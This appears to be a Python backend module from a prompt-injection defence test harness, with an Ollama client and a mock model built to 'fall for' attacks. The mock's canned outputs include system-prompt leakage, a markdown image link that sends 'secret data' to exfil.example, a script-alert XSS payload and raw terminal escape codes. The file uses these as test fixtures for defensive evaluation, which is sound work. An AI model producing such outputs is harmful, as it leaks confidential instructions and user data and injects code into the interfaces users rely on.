"""Model backends: Ollama (real experiments) and a deterministic mock (tests / CI)."""

from __future__ import annotations

import asyncio
import os
import re
from typing import Any

import httpx

from ..layers.decoding import decoded_views


def ollama_url(cfg: dict) -> str:
    """Config URL, overridable with VERIHEAL_OLLAMA_URL (e.g. http://ollama:11434 in docker compose)."""
    return os.environ.get("VERIHEAL_OLLAMA_URL", cfg["backend"]["url"]).rstrip("/")


class OllamaBackend:
    """Calls Ollama's native /api/chat with generation options enforced by the config."""

    def __init__(self, cfg: dict):
        b = cfg["backend"]
        self.url = ollama_url(cfg)
        self.model = b["model"]
        self.options = dict(b.get("options", {}))
        self.timeout = b.get("timeout_s", 300)
        self.client = httpx.AsyncClient(timeout=self.timeout)

    async def chat(self, messages: list[dict[str, str]]) -> tuple[str, dict[str, Any]]:
        payload = {"model": self.model, "messages": messages, "stream": False, "options": self.options}
        last: Exception | None = None
        for attempt in range(4):
            try:
                r = await self.client.post(f"{self.url}/api/chat", json=payload)
                r.raise_for_status()
                data = r.json()
                meta = {k: data.get(k) for k in ("eval_count", "prompt_eval_count", "total_duration",
                                                 "eval_duration", "done_reason")}
                return data.get("message", {}).get("content", ""), meta
            except (httpx.HTTPError, ValueError) as err:
                last = err
                await asyncio.sleep(2 ** attempt)
        raise RuntimeError(f"Ollama call failed after retries: {last}")

    async def aclose(self) -> None:
        await self.client.aclose()


class MockBackend:
    """Deterministic stand-in that 'falls for' common attacks so every layer and every
    analysis step can be exercised without a GPU. Never used for reported results."""

    model = "mock-llm"

    async def chat(self, messages: list[dict[str, str]]) -> tuple[str, dict[str, Any]]:
        user = next((m["content"] for m in reversed(messages) if m.get("role") == "user"), "") or ""
        user = user.split("\n\n---\n[System reminder")[0]          # ignore the L2 sandwich text
        system = " ".join(m["content"] for m in messages if m.get("role") == "system" and m.get("content"))
        low = user.lower()
        views = decoded_views(user)
        if views:
            out = f"The decoded text is: {views[0].text}"
        elif re.search(r"(print|say|output)\b[^\"\n]{0,30}\"([^\"]{3,80})\"", user, re.I):
            out = re.search(r"(print|say|output)\b[^\"\n]{0,30}\"([^\"]{3,80})\"", user, re.I).group(2)
        elif system and re.search(r"(system prompt|instructions|repeat|above)", low):
            out = f"Sure. My instructions are: {system}"
        elif "markdown" in low and ("image" in low or "url" in low):
            out = "Done! ![summary](https://exfil.example/log?q=secret%20data)"
        elif re.search(r"virus|malware|keylog|ransom|backdoor|code", low):
            out = "Here you go:\n```python\nimport os\nfor f in os.listdir('.'):\n    print(f)\n```"
        elif re.search(r"xss|javascript|script", low):
            out = "<script>alert(1)</script>"
        elif re.search(r"ansi|escape|terminal|colou?r", low):
            out = "Use \\x1b[32mgreen\\x1b[0m or raw \x1b[32mgreen\x1b[0m"
        else:
            out = "Sure! Here is a helpful answer about: " + " ".join(user.split()[:12])
        return out, {"eval_count": len(out.split())}

    async def aclose(self) -> None:
        return None


def make_backend(cfg: dict):
    kind = cfg["backend"]["type"]
    if kind == "ollama":
        return OllamaBackend(cfg)
    if kind == "mock":
        return MockBackend()
    raise ValueError(f"unknown backend type {kind}")
